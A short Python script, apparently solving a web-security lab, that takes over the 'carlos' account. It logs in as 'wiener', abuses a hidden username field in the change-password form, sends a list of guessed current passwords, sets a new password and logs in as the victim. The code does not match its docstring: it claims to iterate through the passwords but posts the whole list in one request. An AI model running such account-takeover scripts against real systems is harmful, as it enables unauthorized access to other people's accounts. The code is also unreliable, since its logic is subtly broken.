"""
Task: the lab is vulbale to change password, the change password form has a hidden field username which can be changed to arbitary user to change the password without login.

The script exploits a hidden field vulnerability in the password change form to reset the `carlos` user's password without authentication. It logs in as `wiener` to obtain a valid session, 
iterates through a password list to satisfy the `current-password` requirement (bypassing verification via the manipulated `username` field), sets a new known password, and finally verifies 
the account takeover by logging in as `carlos`.
"""
import requests

session = requests.session()
base_url = 'https://0ab100c303f75c9f824839d4007f0008.web-security-academy.net/'

payload = {
    'username': 'wiener',
    'password': 'peter'
}

login_response = session.post(f'{base_url}/login', data=payload, allow_redirects=False)
with open('./credentials/passwords.txt') as f:
    passwords = [line.strip() for line in f]
    change_payload = {
        'username': 'carlos',
        'current-password': passwords,
        'new-password-1': 'password',
        'new-password-2': 'password'
    }

    r = session.post(f'{base_url}/my-account/change-password', data=change_payload)

payload = {
    'username': 'carlos',
    'password': 'password'
}

response = session.post(f'{base_url}/login', data=payload)
print(response.text)